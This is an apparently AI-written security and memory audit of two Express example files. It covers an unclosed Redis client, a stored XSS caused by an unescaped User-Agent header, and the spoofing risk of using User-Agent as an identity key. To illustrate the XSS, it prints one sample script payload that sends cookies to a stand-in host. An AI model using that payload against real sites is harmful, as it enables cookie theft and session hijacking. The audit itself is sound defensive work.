# Security & Memory Audit

## 1. Memory Leak — `examples/search/index.js`

One memory leak issue found:

**Redis client is never closed (line 18)**

`var db = redis.createClient()` creates a persistent Redis connection that is never closed. If the process receives a termination signal (SIGTERM, SIGINT, etc.), the Redis client and its underlying TCP connection are never cleaned up. Over time in environments that restart frequently, this can cause:

- Dangling TCP connections on the Redis server side
- Redis server eventually hitting connection limits

**The fix** would be to add a cleanup handler:

```js
process.on('SIGTERM', () => db.quit());
process.on('SIGINT', () => db.quit());
```

No other memory leaks are present — the route handler at line 52 correctly passes errors to `next(err)` rather than swallowing them, and the static file serving is handled by middleware without manual resource allocation.

---

## 2. Security Issues — `examples/online/index.js`

Two security issues found:

### Issue 1: Cross-Site Scripting (XSS) — lines 41–43 and 53 (High severity)

The `User-Agent` header is stored in Redis (line 32) and then rendered directly into HTML without any escaping:

```js
return '<li>' + id + '</li>';  // line 42 — id is raw User-Agent string
res.send('<p>Users online: ' + ids.length + '</p>' + list(ids));  // line 53
```

An attacker can send a crafted request with a `User-Agent` like:
```
<script>document.location='https://evil.com/steal?c='+document.cookie</script>
```
This gets stored in Redis and served as raw HTML to every user who visits `/`, executing the script in their browser. This is a **stored XSS** vulnerability.

### Issue 2: User-Agent as Identity Tracking Key — line 32 (Medium severity)

```js
online.add(req.headers['user-agent']);
```

`User-Agent` is attacker-controlled and trivially spoofed. Any client can impersonate any other client by copying their UA string, or flood Redis with unique UA strings to cause unbounded memory growth in Redis (a denial-of-service / resource exhaustion vector). The comment on line 28 even acknowledges this is a placeholder (`you would use req.user.id`), but as shipped it is a real risk.

### Summary

| # | Issue | Severity | Lines |
|---|-------|----------|-------|
| 1 | Stored XSS via unescaped User-Agent in HTML response | High | 32, 41–43, 53 |
| 2 | Attacker-controlled key used for identity / Redis resource exhaustion | Medium | 32 |
